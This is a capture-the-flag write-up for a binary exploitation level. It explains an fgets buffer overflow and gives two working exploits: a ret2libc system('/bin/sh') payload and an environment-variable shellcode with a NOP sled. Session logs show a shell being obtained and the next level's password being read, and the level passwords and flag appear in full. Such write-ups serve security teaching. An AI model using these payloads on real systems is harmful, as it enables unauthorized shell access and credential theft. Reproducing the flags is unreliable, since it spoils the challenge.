## Access for level01
```
uSq2ehEGT6c9S24zbshexZQBXUGrncxn5sD5QfGL
```

## Explanation
The `fgets` call reads up to `0x64` bytes into a `0x40-byte buffer`, causing an overflow that lets us overwrite the return address and execute `shellcode`.


## Exploitation

### Method 1

> System Address
```
print system
system 0xf7e6aed0
```

> '/bin/sh' Address
```
find __libc_start_main, +999999999, "/bin/sh"
/bin/sh
0xf7f897ec:	 "/bin/sh"
```

> Payload

```
printf "dat_wil%.93d""%.235d"'\xd0\xae\xe6\xf7\x70\xeb\xe5\xf7\xec\x97\xf8\xf7'
```

> Getting the flag

```
level01@OverRide:~$ (printf "dat_wil%.93d""%.235d"'\xd0\xae\xe6\xf7\x70\xeb\xe5\xf7\xec\x97\xf8\xf7'; cat) | ./level01
********* ADMIN LOGIN PROMPT *********
Enter Username: verifying username....

Enter Password: 
whoami
nope, incorrect password...

whoami
level02
cat /home/users/level02/.pass
PwBLgNa8p8MTKW57S7zxVAQCxnCpV8JqTTs9XEBv
```

### Method2

> Exporting shell code

```
export SHELLCODE=`python -c 'print "\x90" * 800 + "\x31\xc0\x50\x68\x2f\x2f\x73\x68\x68\x2f\x62\x69\x6e\x89\xe3\x31\xc9\x31\xd2\xb0\x0b\xcd\x80"'`
```

> Get env address

```
(gdb) x/40wx *environ
0xffffd4cf:	0x505f434c	0x52455041	0x5f6e653d	0x552e5355 ...
```

Picking 0xffffd54e who is located in the middle of the nops instructions. Transforms it into little endian `\x4e\xd5\xff\xff`

> Payload

```
printf "dat_wil%.93d""%.235d"'\x4e\xd5\xff\xff'
```

> Getting the flag

```
level01@OverRide:~$ (printf "dat_wil%.93d""%.235d"'\x4e\xd5\xff\xff'; cat) | ./level01 
********* ADMIN LOGIN PROMPT *********
Enter Username: verifying username....

Enter Password: 
whoami
nope, incorrect password...

whoami
level02
cat /home/users/level02/.pass
PwBLgNa8p8MTKW57S7zxVAQCxnCpV8JqTTs9XEBv
```

## Flag for level02
```
PwBLgNa8p8MTKW57S7zxVAQCxnCpV8JqTTs9XEBv
```
